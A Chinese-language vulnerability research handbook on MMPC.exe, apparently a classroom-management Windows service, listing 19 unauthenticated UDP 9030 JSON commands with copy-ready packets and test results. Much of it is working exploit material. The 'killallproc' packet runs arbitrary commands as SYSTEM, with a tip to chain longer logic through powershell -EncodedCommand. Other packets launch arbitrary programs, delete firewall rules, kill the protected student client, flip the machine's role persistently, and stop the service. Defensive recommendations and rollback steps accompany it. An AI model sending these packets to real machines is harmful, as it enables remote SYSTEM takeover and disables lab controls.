# MMPC `UDP 9030` 报文全集（19 条命令）与实测手册

> 目标：`MMPC.exe`（Windows 服务、`SYSTEM`、Session 0）在 **UDP 9030** 上暴露的无认证命令总线。
> 证据：REA 6.8.0 + Ghidra 12.1.3（样本 `MMPC.exe` SHA256 `2588ef277a114f035e09d415d95ca8dd2038b8014696e82a2577cf0e7ee5437d`）
> ＋ GitHub Actions 真机实测（runs `42393078311` / `42436930369` / `42438005831`）。
> 配套脚本：`tools/mmpc9030_gui.py`（Python 3.8 / tkinter+ttk，vista 主题）。
> 生成日期：2026-11-08。**仅用于自有资产的授权测试。**

---

## 0. 一页速查

| 项 | 值 |
|---|---|
| 传输 | **UDP 单播数据报**（不是 TCP） |
| 目标端口 | **9030**（硬编码 `0x2346`） |
| 绑定地址 | `0.0.0.0:9030` + `[::]:9030`（**通配**，内网可直连） |
| 载荷 | **UTF-8 JSON 文本**，长度 `n` 必须满足 `0 < n < 0x400`，即 **1–1023 字节** |
| 分派键 | JSON 顶层 **`type`** 字段（字符串） |
| 认证 | **无**（无 token / 会话 / 签名 / 来源校验） |
| 回包 | 默认**不回**；仅 `desktop-type` / `terminal-mac` / `idv-terminal-mac` 会回包到**发送方地址** |
| 执行身份 | **`NT AUTHORITY\SYSTEM`**（已实测：`whoami` 输出 `nt authority\system`） |
| 越界行为 | 长度 ≥1024 字节 → 整包丢弃；非 JSON / `type` 非字符串 → 丢弃；未知 `type` → 仅打日志 |

**最长报文**：JSON 序列化后（`separators=(",",":")`）字节数必须 ≤ 1023，否则服务端根本不解析。

---

## 1. 通用报文骨架

```json
{"type":"<命令名>", "<字段1>":"<值1>", "<字段2>":"<值2>"}
```

- 必须是一个 **JSON 对象**，`type` 必须是**字符串**（分派器先 `FUN_00448880(json,"type")` 检查存在、
  再 `FUN_004488c0` 检查是字符串，然后 `FUN_00448000` 取值）。
- 字段名**大小写敏感**（`teaIp` 不能写成 `teaip`）。
- 未列出的字段会被忽略。
- 数值字段（如 `broadcast`）可传数字；字符串字段（如 `time`）需按模板给。

---

## 2. 全部 19 条命令（可直接发送）

> 「危险」为该命令在**学生机**上的实际影响。「状态」= 证据等级：
> **实测** = 已在 GitHub Actions 真机发过包并观察到结果；**静态** = REA 逐字核实但未发包。

| # | `type` | 附加字段 | 动作（逐字要点） | 执行身份 | 无人值守可观测结果 | 危险 | 状态 |
|---|---|---|---|---|---|---|---|
| 1 | `desktop-type` | — | 依 `ctx+0x15a` 取 `"vdi"`/`"non-vdi"`，`async_send_to` **回包给发送方** | SYSTEM | **有回包** | 低 | 静态 |
| 2 | `terminal-mac` | — | 取 `ctx+0x15b` 的 MAC，`async_send_to` **回包** | SYSTEM | **有回包** | 低 | 静态 |
| 3 | `idv-terminal-mac` | — | 取终端标识后 `async_send_to` **回包** | SYSTEM | **有回包** | 低 | 静态 |
| 4 | `set-teaAndStu-ip` | `teaIp`,`stuIp` | 写入会话对象 `std::string +0x124`(teaIp) / `+0x13c`(stuIp) + 日志；**为 `start-multiclient` 预置命令行参数**（消费者：`0x4392dc/0x4392f8` 读这两字段 → `MultiClient.exe <teaIp> <stuIp>`）；桌面模式 `+0x154 != 0` 时再发 `stop-deamon-multiclient` + 杀渲染进程 | SYSTEM | 无**即时**外部副作用；但会决定后续 `start-multiclient` 的启动参数 | 低 | 静态 + 抓包（2026-09-22 每次 9003 建连后 0.1–1.1 s 内出现） |
| 5 | `daemon` | — | `ctx+0x48=0; ctx+0x118=1` ⇒ **开启学生端守护**（恢复用） | SYSTEM | 无（可看是否重新拉起 Student.exe） | 低（恢复项） | 静态 |
| 6 | `npd-auto` | — | 起 `DeviceControl_x86/x64.exe`，取 pid 后 `AntiHelper!AddProcessPid` 交内核驱动保护 | SYSTEM | 新进程 `DeviceControl_x64.exe` | 中 | 静态 |
| 7 | `start-lissNet` | `ip`,`mac`,`filepath` | 拼 `"x86\LISSNetInfoSniffer.exe "<ip>" "<mac>" "<filepath>"` → `CreateProcessAsUserW(winsta0\default)` | 登录用户 | 新进程 `LissnNetInfoSniffer.exe` | 中 | 静态 |
| 8 | `start-multiclient` | —（用已存 `teaIp`/`stuIp`） | `ctx+0x55==0`：只发 `stop-deamon-multiclient` 并杀 MultiClient/AudioRender/ScreenRender/Barrage；`!=0`：以 `winsta0\winlogon` 启 `MultiClient.exe <teaIp> <stuIp>` | SYSTEM | 取决于模式 | 中 | 静态 |
| 9 | `kill-deviceControl` | — | `DelProcessPid(ctx+0x163)` 解保护 + `TerminateProcess` DeviceControl_x64/x86 | SYSTEM | 进程消失 | 中 | 静态 |
| 10 | `quit-daemon` | — | `ctx+0x118=0` ⇒ **关闭学生端守护**（配合 #11） | SYSTEM | 无 | 中 | 静态 |
| 11 | `regedit-broadcast` | `broadcast`(数值) | `RegCreateKeyExW(HKLM,"SOFTWARE\OCloud")` + `RegSetValueExW("Broadcasting",REG_DWORD,val)` | SYSTEM | 注册表值变化 | 高 | 静态 |
| 12 | `multi-config` | `exePath` | 取 EXPLORER 令牌 → `CreateProcessAsUserW(..., lpDesktop="winsta0\default")` **启动任意程序** | 登录用户 | 新进程（任意） | 高 | 静态 |
| 13 | `uninstall` | — | 读安装目录 `add.map`，逐行拼 `MMC_` 前缀去重后删防火墙规则；日志 `FireWall Uninstall` | SYSTEM | 防火墙规则减少 | 高 | 静态 |
| 14 | `set-time` | `time` | `FUN_0043ba00()` 解析为 `SYSTEMTIME` → `SetLocalTime()` | SYSTEM | 系统时间变化 | 高 | 静态 |
| 15 | `kill-student` | — | `DelProcessPid(ctx+0x162)` 解保护 + `TerminateProcess("Student.exe")` | SYSTEM | `Student.exe` 消失（可能被守护拉起） | 高 | 静态 |
| 16 | `start-teacher` | — | `WritePrivateProfileStringW("TeaSide","Flag","1",TeaSide.ini)` → 起 `Teacher.exe` | 登录用户 | 新进程 `Teacher.exe`；`TeaSide.ini` 被改 | 高（**持久化**） | **实测**（run `42393078311`/`42438005831`） |
| 17 | `quit` | — | `io_context::stop()`（`PostQueuedCompletionStatus`）⇒ **MMPC 自身停摆** | SYSTEM | 9030 全部命令失效（直到服务重启） | 高（服务 DoS） | 静态 |
| 18 | `vdi` | `assist`,`desktop` | 内部匹配 `"kvm"` 后取对象调其虚函数；日志 `result:%s,client_ip:%s` | SYSTEM | 无 | 中 | 静态（字段级证实） |
| 19 | `killallproc` | `cmd1`,`cmd3` | **把 `cmd3` 写入 `kill3.bat`（安装目录）→ `CreateProcessW` 执行**；非 Win10 时再把 `cmd1` 写入 `kill1.bat` 并执行 | **SYSTEM** | **任意副作用**（文件/进程/服务） | **极高（SYSTEM RCE）** | **实测**（run `42436930369`：`whoami`=`nt authority\system`） |

> ⚠ **回归实测（2026-11-08，run `42443034555`）**：19 条命令全部发过一遍，
> **17 条按预期生效**；`set-time` 与 `start-lissNet` **实测未生效**，原因已定位到指令/文件级，
> 见 **§9 回归矩阵**。表中「状态」列为静态证据等级，实测结论以 §9 为准。

---

## 3. 可直接复制的报文样例

### 3.1 无害信息查询（会回包，推荐先跑这三条）

```json
{"type":"desktop-type"}
{"type":"terminal-mac"}
{"type":"idv-terminal-mac"}
```

> 回包内容发到**发送方源地址:源端口**，因此脚本必须用**同一个 socket** 发送并 `recvfrom` 收。
> `desktop-type` 回 `"vdi"` 或 `"non-vdi"`；两条 mac 命令回终端/MAC 标识字符串。

### 3.2 无害但可观测（验证“命令确实被执行”）

```json
{"type":"npd-auto"}
```
> 观察：目标机进程列表出现 `DeviceControl_x64.exe`（或 `_x86`）。

```json
{"type":"set-teaAndStu-ip","teaIp":"10.1.2.3","stuIp":"10.1.2.4"}
```
> 观察：**无即时外部副作用**（只写 MMPC 会话对象），但它不是“无意义命令”——它是 `start-multiclient` 的参数来源：学生端在每次 9003 建连后都会先发它（抓包 30.9 s / 163.7 s），以便教师端随后让 MMPC 拉起 MultiClient 时命令行里带正确的 `<teaIp> <stuIp>`。

### 3.3 SYSTEM 任意命令执行（`killallproc`，**用 marker 文件做判据**）

```json
{"type":"killallproc","cmd3":"echo OK> C:\\oe_test_9030.txt & whoami>> C:\\oe_test_9030.txt & ver>> C:\\oe_test_9030.txt"}
```

判据（在目标机上查看）：
```
C:\oe_test_9030.txt
  OK
  nt authority\system
  <Windows 版本>
```
说明：
- `cmd3` 会被**原样**写进 `<安装目录>\kill3.bat`（每次覆盖，`_O_TRUNC`）后执行；
- 单包上限 1023 字节，`cmd3` 实际可用约 **1000 字节**；需要更长逻辑时用 `&` 串或 `powershell -NoP -W Hidden -EncodedCommand`；
- `cmd1` 只在 **Windows 7/8/8.1** 生效（`FUN_00439ef0()` 判 `major==10 && minor==0`），Win10/11 上无效；
- 只发 `cmd1` 会**清空** `kill3.bat`（写空串+换行），可用于破坏既有脚本。

**正常业务里这两个字段是什么**（2026-11-08 逐字核实，`<U>` = 当前登录用户名）：

| 字段 | 正版 `Student.exe` 实际发送的内容 | 落到哪个文件 |
|---|---|---|
| `cmd1` | `taskkill /F /FI "USERNAME eq <U>" /IM explorer.exe` | `kill1.bat`（仅 Win7/8 执行） |
| `cmd3` | `taskkill /F /FI "USERNAME eq <U>" /FI "IMAGENAME ne explorer.exe" /FI "IMAGENAME ne dwm.exe"` + 每个 `protectPaths` 项一个 ` /FI "IMAGENAME ne <项>"` | `kill3.bat`（总是执行） |

> 即 `cmd1` = 「只杀 explorer」，`cmd3` = 「杀该用户其余全部进程、但保留 explorer/dwm/受保护程序」。
> 合法发送方是 `Student.exe!FUN_004a3770`，目标是 `127.0.0.1:9030`（本机 MMPC）——**任何本机进程都能发同样的包**。

**字段缺失/类型异常的行为**（同样已实测＋静态双确认）：

| 报文 | 接收侧结果 |
|---|---|
| 不带 `cmd1`/`cmd3`，或值为 `null` | `json.get<std::string>()` 的 `type==0` 分支返回**空串**（不抛异常）⇒ 写出空 `.bat` 并照常 `CreateProcessW`，无副作用 |
| `cmd1`/`cmd3` 为**数字/布尔** | 走 `FUN_00448000` default 分支 → `FUN_00449290`（`no_return`/throw）⇒ 接收线程抛异常，可作为廉价 **DoS 探针** |
| `cmd1`/`cmd3` 为字符串 | 原样写入对应 `.bat`（本命令的利用方式） |

### 3.4 让某台学生机「退出学生端」并保持退出（两步）

```json
{"type":"quit-daemon"}
{"type":"kill-student"}
```
- 为什么两步：学生端身份下 `ctx+0x118=1`，有 **3 秒自挂定时器** `FUN_00437df0` 会检查 `Student.exe`
  并在缺失时用 `CreateProcessAsUserW` 拉起 + `AddProcessPid` 交内核驱动保护；`quit-daemon` 先把它关掉。
- 若该机已被 `start-teacher` 改成**教师端**（`TeaSide.ini [TeaSide] Flag=1`），`ctx+0x118=0`，
  **单发 `kill-student` 即可**且不会自动重启。
- 恢复：`{"type":"daemon"}`（若身份被改，还需把 `TeaSide.ini` 的 `Flag` 改回 `0` 并重启 MMPC 服务）。

### 3.5 持久化 / 配置改动（谨慎）

```json
{"type":"start-teacher"}
```
> 写 `<安装目录>\TeaSide.ini` 的 `[TeaSide] Flag=1`，并起 `Teacher.exe`。**重启 MMPC 服务后该机会以
> `Teacher Side.` 身份运行**（不再守护 `Student.exe`、不再开 AntiFunc）。

```json
{"type":"regedit-broadcast","broadcast":1}
```
> 写 `HKLM\SOFTWARE\OCloud\Broadcasting`（REG_DWORD）。

```json
{"type":"uninstall"}
```
> 批量删除 `MMC_` 前缀的防火墙规则（会降低后续访问阻力，**测完务必还原**）。

### 3.6 服务级 DoS（不可逆直到重启服务）

```json
{"type":"quit"}
```
> MMPC 的 `io_context` 停止 ⇒ 之后所有 9030 命令都不再生效，直到 `Restart-Service MMPC`。

### 3.7 以登录用户身份启动任意程序

```json
{"type":"multi-config","exePath":"C:\\Windows\\System32\\calc.exe"}
```
> 在**当前登录用户的交互桌面**（`winsta0\default`）启动指定程序。
> `exePath` 完全来自报文，等价于「远程拉起任意程序」。

---

## 4. 报文限制与坑

| 限制 | 细节 |
|---|---|
| 长度 | `0 < n < 0x400`（1–1023 字节，含 JSON 花括号）。超限**整包丢弃**，不会截断。 |
| 编码 | UTF-8。非 ASCII 字段（中文路径）会被转义成 `\uXXXX`，**转义后长度**才是实际字节数。 |
| `type` 类型 | 必须是 JSON 字符串；数字/对象/布尔一律丢弃。 |
| 分派 | 完全字符串相等匹配，不区分大小写？—— **区分**（`FUN_0041dc60` 为精确比较）。 |
| 回包 | 仅 3 条信息查询会回；其余无响应，**只能靠副作用判断成败**。 |
| 重放 | 无防重放（无序列号/时间戳），同一条可反复发。 |
| 防火墙 | 实测 runner 上服务安装后系统未拦；**真实机房是否放行入站 UDP 9030 需自行确认**。 |
| 杀软/EDR | `SYSTEM` 写安装目录 `.bat` 并执行属高告警行为，可能被拦截（本报告实测环境无第三方 AV）。 |

---

## 5. 建议的实测顺序（由无害到破坏）

| 阶段 | 命令 | 期望观察 | 是否需要还原 |
|---|---|---|---|
| P0 连通性 | `{"type":"desktop-type"}` | 收到回包 | 否 |
| P0 指纹 | `terminal-mac` / `idv-terminal-mac` | 收到 MAC | 否 |
| P1 通道确认 | `set-teaAndStu-ip` | 无即时现象；但为后续 `start-multiclient` 预置 `teaIp/stuIp`（抓包实测学生端建连后必发） | 否 |
| P1 可观测 | `npd-auto` | 出现 `DeviceControl_x64.exe` | 否（若原本没有可 `kill-deviceControl`） |
| P2 角色验证 | `start-teacher` | 出现 `Teacher.exe` + `TeaSide.ini` 变化 | **是**（改回 `Flag=0`） |
| P3 退出学生端 | `quit-daemon` → `kill-student` | `Student.exe` 消失且 10 秒不回来 | **是**（`daemon`） |
| P4 SYSTEM RCE | `killallproc`（写 marker） | `C:\oe_test_9030.txt` 内容含 `nt authority\system` | 删 marker + `kill3.bat` |
| P5 破坏性（可选） | `set-time` / `uninstall` / `regedit-broadcast` / `quit` | 时间/防火墙/注册表/服务状态变化 | **是（务必记录原值）** |

> **P2 之前请先备份** `<安装目录>\TeaSide.ini`；**P5 之前请先导出** `netsh advfirewall export`、系统时间、注册表原值。

---

## 6. 恢复/回滚清单

| 操作 | 回滚命令 |
|---|---|
| `start-teacher` | 编辑 `<安装目录>\TeaSide.ini` → `[TeaSide]` 下 `Flag=0`；`Restart-Service MMPC` |
| `quit-daemon` + `kill-student` | `{"type":"daemon"}`（或重启 MMPC 服务） |
| `killallproc` | 删除 `C:\oe_test_9030.txt` 与 `<安装目录>\kill3.bat` |
| `multi-config` | 关闭被拉起的程序 |
| `npd-auto` | `{"type":"kill-deviceControl"}` |
| `regedit-broadcast` | `Remove-ItemProperty HKLM:\SOFTWARE\OCloud -Name Broadcasting` |
| `uninstall` | `netsh advfirewall import <备份.wfw>`（或用 `netsh advfirewall reset`） |
| `set-time` | 重新同步：`w32tm /resync` 或手工改回 |
| `quit` | `Restart-Service MMPC` |

---

## 7. 证据索引

| 结论 | 证据 |
|---|---|
| 9030 = UDP 通配绑定，无 TCP | run `42392237879`/`42392814499`/`42393078311` 的 `netstat`/`Get-NetUDPEndpoint` 快照 |
| 收包回调与 1023 字节上限 | REA `analyze_function @0x439ab0` → `ev_a61437ef3916b7fef5649f296bf8ec27c60cac921313327ffd29ba16d832733e` |
| 19 条命令分派与字段 | REA `analyze_function @0x438b70` → `ev_880d412ceb9cd28b86c70b48676e5d41240e4035351775a68831aa0ea91324a2` |
| `killallproc` 写 bat + 执行 | REA `procedure_pseudo_code @0x43a010` → `ev_fa0fc3f839af53cdee6d5a279203f1935d289843ac5f5e0fbe8c3b56c19f745c` |
| `ofstream`/`endl`/`close`/`RtlGetNtVersionNumbers` | REA batch → `ev_f7c2f2df53b3c68241764e84a41e7e362c091015a29d9b6b2cd0e8651827953d` |
| `CreateProcessW` 启动器 / HKLM 写 | REA batch → `ev_61f97ccac39dde07e2c17b0daca42c322529421150b62412798edc2b91f373fa` |
| `std::_Fiopen(path, mode, _Prot)`，`0x40`=`_SH_DENYNO` | REA `procedure_pseudo_code @0x408980` → `ev_2cc6b23945d8c4f84d80d302e851a5c0ca4b3a420186b12de92269faa52496dc` |
| `start-teacher` 写 `TeaSide.ini Flag=1` + 起 `Teacher.exe` | REA `analyze_function @0x43b930` → `ev_63c7d1d005338d79c9d622479ceae51bfd8b09e1907dc4ef834eed0df5fc1517` |
| `CreateProcessAsUserW(winsta0\default)` | REA `analyze_function @0x43b3a0` → `ev_c1f6f178438142da37f54d22bc1cdfb318996167c5f77ee7da8c623dbb8258c2` |
| `TerminateProcess` 杀进程 | REA `analyze_function @0x4413b0` → `ev_24ba375c80c5220dc8b907ee148a98a3c1bcbb6a95d8df2f2d6457beac494ae4` |
| 看门狗 3 秒 + `ctx+0x118` 开关 | REA batch → `ev_9a61d5fe39a41bbed71f5e92000ef1e2a298185de8e0df99d8f92ccc7acab52d` |
| `AntiHelper.dll` 4 导出全是 `mtpcpt_link` IOCTL | REA exports/decompile → `ev_083f3fd66c896e7165b1c99944509d73dda523eb8a21a250c2d676e23a65c3de`、`ev_a8ce2fe1f18a71a298fb6af39d7330dac1e09cca821d3f2f8b1d534036392b74` |
| `TeaSide.ini [TeaSide] Flag` 是教师端判据 | REA `xrefs @0x46B0C0` + `analyze_function @0x435230` → `ev_8bc7912f95cfcbb2f1bb19cd4f82914f7c5965c9399454c14ef9c5188bea81d8`、`ev_65ec4ce3e349ec72a7f37e7ff85432cfb99d9cd0f1f441b3752b7e72107d7950` |
| `killallproc` 实测 SYSTEM 执行 | run `42436930369`：`C:\Windows\Temp\oe_whoami.txt` = `nt authority\system` |
| `kill3.bat` 落盘安装目录 / Win10 上 `kill1.bat` 不生成 | run `42438005831`：`report.json → mmpc_probe.via_lan.bats_after` |
| `kill1.bat`/`kill3.bat` 原用途 = `taskkill /F /FI "USERNAME eq …" /FI "IMAGENAME ne explorer.exe|dwm.exe" + protectPaths` | `Student.exe` `FUN_00493a80` 内字面量 `0x5896B0`/`0x5896D4`/`0x589670`/`0x58965C`；REA `PUSH 0x5896B0 @0x49510A` → `ev_46df11164fa210f6433f3fade8ef7cddae13b3ac05182ebd2b2e107ef4d63d98` |
| `killallproc` 发送方 = `Student.exe!FUN_004a3770` → `127.0.0.1:9030` | REA `procedure_pseudo_code @0x4a3770` → `ev_21472ce40d83ca5f53a06bf214ae1a7ffff748e9e09e789dcb39ae1812635972` |

---

## 8. 防护建议（给校方/厂商）

1. 把 `UDP 9030` 的入站限制为 `127.0.0.1` 与教师机 IP（应用侧本意就是本机 IPC）。
2. 给 9030 报文加**来源校验**（校验发送方 IP + 一个随机挑战/序列号），或改用命名管道 + ACL。
3. `killallproc` 改为**固定脚本内容**（不接受报文传入的命令文本），或改为调用进程内 API。
4. `start-teacher` 写 `TeaSide.ini` 前要求管理员令牌/签名，避免角色被远程翻转。
5. 对安装目录做**文件完整性监控**（`kill1.bat`/`kill3.bat`/`TeaSide.ini` 的任何变更都应告警）。
6. 为 MMPC 服务启用低权限账户（当前是 `SYSTEM`，把危害放大到最高）。

---

## 9. 全命令回归实测矩阵（run `42443034555`，2026-11-08）

环境：GitHub Actions `windows-latest`（Windows 10.0.26100），Os-Easy 完整版，`MMPC.exe` 以 Windows 服务
（`SYSTEM`）运行，`Student.exe`/`LissHelper.exe` 同时在跑。探针 `tools/mmpc_regress.py` 依次发送全部 19 条，
记录「回包 / 新进程 / 文件 / 注册表 / 时间 / 防火墙 / 日志」多路判据。日志取自安装目录 `log.txt`。

### 9.1 逐条结果

| # | 命令 | 结果 | 实测证据 |
|---|---|---|---|
| 1 | `desktop-type` | ✅ 回包 `non-vdi` | 探针收到 `from 127.0.0.1:9030 'non-vdi'` |
| 2 | `terminal-mac` | ✅ 回包 `Null` | 非 VDI 环境无 MAC，回 `Null` |
| 3 | `idv-terminal-mac` | ✅ 回包 `Null` | 同上 |
| 4 | `set-teaAndStu-ip` | ✅ 执行 | 日志 `teaIp:10.1.0.116,stuIp:10.1.0.116` |
| 5 | `daemon` | ✅ 执行并生效 | 日志 `CreateProcessAsUser ok!` → `start path:...\Student.exe, pid:7924`；`Open AntiFunc..!`；进程表出现 `student.exe` |
| 6 | `npd-auto` | ✅ 执行 | 日志 `start npd` → `start protect devicecontrol pid:7132`；进程表出现 `devicecontrol_x64.exe` |
| 7 | `start-lissNet` | ❌ **失败** | 日志：`start-lissNet:...\oe\x64\LISSNetInfoSniffer.exe "10.1.0.116" ...` → **`CreateProcess failed. error code = 2`**（ERROR_FILE_NOT_FOUND） |
| 8 | `start-multiclient` | ✅ 执行但无副作用（符合预期） | 普通机器 `ctx+0x55 == 0`，只发 `stop-deamon-multiclient` |
| 9 | `kill-deviceControl` | ✅ 生效 | 进程表 `devicecontrol_*` 消失 |
| 10 | `quit-daemon` | ✅ 生效 | 日志 `Close AntiFunc..!`、`close curPath :...\548861465`；随后 8 秒复查 `Student.exe` 未回来 |
| 11 | `regedit-broadcast` | ✅ 生效 | 日志 `broadcast state:1` → `new`；注册表 `HKLM\SOFTWARE\OCloud\Broadcasting = 1`（REG_DWORD） |
| 12 | `multi-config` | ✅ 生效 | 新进程 `notepad.exe`；日志 `CreateProcessAsUser ok!` + `multiConfigPath:...` |
| 13 | `uninstall` | ✅ 生效 | 日志 `FireWall Uninstall`；防火墙规则 `MMC_` 前缀 **21 → 0**，总数 369 → 348 |
| 14 | `set-time` | ❌ **无效** | 6 种格式全部发送，系统本地时间**均未变化**（每次仅 +1 秒自然流逝）；日志只有 6 行 `receive type:set-time`，无任何执行痕迹 |
| 15 | `kill-student` | ✅ 生效 | 进程表 `student.exe` 消失，8 秒复查仍不在 |
| 16 | `start-teacher` | ✅ 生效 | 新进程 `teacher.exe`；`TeaSide.ini` 内容变为 `[TeaSide]\nFlag=1\n` |
| 17 | `quit` | ✅ 生效 | 之后 `desktop-type` 无回包且 `recvfrom` 返回 **WSAECONNRESET(10054)**（UDP 端口已关闭） |
| 18 | `vdi` | ✅ 执行（环境不满足，返回 false） | 日志：`{"method":"multimedia","args":{"teacher_ip":"1","student_ip":"1"},...}` → `Wait Named Pipe:\\.\Global\com.morningcloud.tcloud.multimedia` → `Pipe Create Error:The system cannot find the file specified.` → `result:false,client_ip:` |
| 19 | `killallproc` | ✅ 生效（SYSTEM） | marker 内容：`REGRESS_OK` / `nt authority\system` / `Microsoft Windows [Version 10.0.26100.33674]`；`<安装>\kill3.bat` 内容 = `cmd3` 原文；`kill1.bat` **不存在**（Win10 分支跳过） |

**跨机路径**：`desktop-type` 发往本机 LAN IP 同样回包 `non-vdi`；`killallproc` 经 LAN IP 发送成功追加
`LAN_OK` 到 marker ⇒ LAN 来源同样可执行 SYSTEM 命令。

### 9.2 修正 ①：`start-lissNet` 在 64 位系统上必然失败（安装包缺陷）

MMPC 按 OS 位数选路径（日志逐字）：

```
start-lissNet:D:\a\Os-Easy\Os-Easy\oe\x64\LISSNetInfoSniffer.exe "10.1.0.116" "AA-BB-CC-DD-EE-FF" "C:\oe_lissnet_probe.txt"
processId:5080,sessionid:2,curSessionId:2
CreateProcess failed. error code = 2
```

`error code 2` = `ERROR_FILE_NOT_FOUND`。核对完整仓库树：**只存在
`samples/os-easy/x86/LISSNetInfoSniffer.exe`，没有 `x64/` 版本**。
而 MMPC 在 64 位 Windows 上固定拼 `x64\...`（`FUN_00441200()` 判位数）⇒ 该命令在 64 位部署中**从未成功**。
（在 32 位系统上会走 `x86\` 路径，理论上可用。）

### 9.3 修正 ②：`set-time` 实测无效，且很可能是代码缺陷

6 种候选格式全部尝试，系统时间均未被修改：

| 格式 | 值 | 结果 |
|---|---|---|
| 8 段 `/` + 星期=0 | `2026/11/08/0/03/38/20/0` | 未变化 |
| 8 段 `/` + 星期=1 | `2026/11/08/1/03/38/20/0` | 未变化 |
| 7 段 `/` | `2026/11/08/03/38/20/0` | 未变化 |
| 6 段 `/` | `2026/11/08/03/38/20` | 未变化 |
| `%Y-%m-%d %H:%M:%S` | `2026-11-08 03:38:20` | 未变化 |
| 紧凑 | `20261108033820` | 未变化 |

静态复核（REA）给出的解释线索：
- `set-time` 分支先把 JSON 的 `time` 取值存到一个局部字符串变量，**但调用 `FUN_0043ba00()` 之前
  复制进参数结构的是另一个局部变量（与 `type` 字符串同一栈槽）**——Ghidra 伪代码显示
  `FUN_004102a0(&stack0xfffffb54, local_2c)`，而 `local_2c` 正是保存 `"set-time"` 的那一个。
- 若确实如此，`FUN_0043ba00` 拿到的永远是字符串 `"set-time"`，按 `/` 切分得不到有效字段，
  校验失败后**不调用** `SetLocalTime` ⇒ 无论发什么 `time` 都无效（与实测 6 连败一致）。
- 另一条并存的可能原因：全库**没有任何 `SeSystemtimePrivilege` 引用**，MMPC 从不显式启用该权限；
  若令牌中该权限未启用，`SetLocalTime` 会静默失败（代码未记录错误）。

> 结论：**不要依赖 `set-time` 改时间**；把它当作「接受但大概率不生效」的命令。
> 若现场测试中它偶然生效，请记录 Windows 版本与位数——那将反证上述缺陷推断。

### 9.4 其他实测补充

- `terminal-mac` / `idv-terminal-mac` 在非 VDI 机器上回包内容为字符串 **`Null`**（不是空包）。
- `vdi` 依赖命名管道 `\\.\Global\com.morningcloud.tcloud.multimedia`；没有 TSpace/VDI 组件时
  `result:false`，但**请求报文仍被完整解析并打出**（`teacher_ip`/`student_ip` 取自 `assist`/`desktop` 两个字段）。
- `quit-daemon` 的副作用比报告之前写的更完整：除了 `ctx+0x118=0`，日志还显示
  `Close AntiFunc..!` 与 `close curPath :<安装目录>\548861465` ⇒ **AntiFunc/驱动保护被一并关闭**，
  这解释了为什么随后 `kill-student` 能一次成功且不被拉回。
- `daemon` 恢复时重跑了完整链路：`CreateProcessAsUser ok!` → 起 `Student.exe` → `Open AntiFunc..!`
  ⇒ 守护开关确实会重启被保护进程。

### 9.5 回归小结

| 类别 | 数量 | 命令 |
|---|---|---|
| 实测生效/符合预期 | 17 | 其余全部 |
| 实测失败（命令被接受但无效果） | 2 | `start-lissNet`（缺 x64 可执行文件）、`set-time`（疑似实参缺陷/权限） |
| 高危且已实测 | 3 | `killallproc`（SYSTEM 任意命令）、`start-teacher`（持久化 Flag=1）、`quit`（服务 DoS） |

---

## 10. GUI 实物截图（GitHub Actions 自动生成）

工作流 `.github/workflows/gui-shot.yml`（workflow id `410863502`）在 `windows-latest` 上：

1. `Start-Process python mmpc9030_gui.py --max --shot <状态>` 启动界面；
2. 取 tkinter 主窗口句柄 → `ShowWindow(hwnd, SW_MAXIMIZE=3)` + `SetForegroundWindow` 强制最大化；
3. 等布局重排后，用 .NET `Graphics.CopyFromScreen` **全屏截图**（1024×768），不做区域裁切。

界面本身的两条分割线都已改为 **`ttk.Panedwindow`**（Windows 下由 vista 主题绘制原生 sash，
不再是 tk 的老式凸起边框）：左右为命令表/参数区，上下为主区/日志区，均可鼠标拖动。

| 截图（1024×768 全屏） | 状态 | 展示内容 |
|---|---|---|
| `tools/shots/shot_01_default.png` | `--shot default` | 初始界面（默认选中第一条命令） |
| `tools/shots/shot_02_killallproc.png` | `--shot killallproc` | 高危命令 + 红色实测警示 + 参数表单 + JSON 预览与字节数 |
| `tools/shots/shot_03_settime.png` | `--shot settime` | `set-time` 的「实测无效」警示与 8 段 `/` 格式默认值 |
| `tools/shots/shot_04_probe.png` | `--shot probe` | 真实发送「安全探测组合」，日志显示 3 条报文均已发送、等待回包超时 |

生成方式（可复现）：

```bash
# 触发截图工作流
curl -X POST -H "Authorization: token $GITHUB_PAT" -H "Content-Type: application/json" \
  -d '{"ref":"main","inputs":{"states":"default,killallproc,settime,probe"}}' \
  https://api.github.com/repos/NYSkyfox/Os-Easy/actions/workflows/gui-shot.yml/dispatches
# 也可以自定义状态序列，例如：
#   states=default,killallproc,settime,probe,lissnet
```

> 说明：截图为 1044×788（1024×768 虚拟屏幕上最大化窗口含边框）；任务栏出现在画面底部属正常现象。
